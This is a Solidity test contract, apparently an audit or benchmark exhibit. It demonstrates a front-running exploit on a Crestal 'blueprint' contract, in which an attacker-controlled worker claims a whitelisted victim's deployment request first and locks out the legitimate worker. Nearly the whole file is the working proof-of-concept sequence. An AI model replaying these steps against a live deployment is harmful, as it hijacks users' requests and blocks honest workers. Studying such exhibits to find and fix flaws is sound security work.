// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_108_L12_r1 is ExhibitHarness {
    MockERC721 internal nft;

    address internal constant VICTIM1 = address(0xB0B1);
    address internal constant VICTIM2 = address(0xB0B2);
    address internal constant ATTACKER_WORKER = address(0xBAD);
    address internal constant LEGIT_WORKER = address(0x600D);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupWhitelistFlow();

        bytes32 p1 = keccak256("whitelist-project-1");
        vm.prank(VICTIM1);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(
            p1, "proposal-1", address(0), "app.crestal.network", 1
        );

        bytes memory claim1 = abi.encodeWithSelector(
            bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)")), p1, req1
        );
        vm.startPrank(LEGIT_WORKER);
        bool okBefore = _probe("legitWorkerClaimsWhitelistRequest", address(blueprint), claim1);
        vm.stopPrank();
        assertTrue(okBefore, "legit worker should claim before attack");

        bytes32 p2 = keccak256("whitelist-project-2");
        vm.prank(VICTIM2);
        bytes32 req2 = blueprint.createAgentWithWhitelistUsers(
            p2, "proposal-2", address(0), "app.crestal.network", 2
        );

        vm.prank(ATTACKER_WORKER);
        blueprint.submitDeploymentRequest(p2, req2);

        (, address claimedWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(claimedWorker, ATTACKER_WORKER, "attacker worker should own request");

        bytes memory claim2 = abi.encodeWithSelector(
            bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)")), p2, req2
        );
        vm.startPrank(LEGIT_WORKER);
        bool okAfter = _probe("legitWorkerClaimsWhitelistRequest", address(blueprint), claim2);
        vm.stopPrank();
        assertFalse(okAfter, "legit worker should be blocked after attack");
    }

    function _setupWhitelistFlow() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(VICTIM1);
        blueprint.addWhitelistAddress(VICTIM2);
        nft.mint(VICTIM1, 1);
        nft.mint(VICTIM2, 2);
    }
}
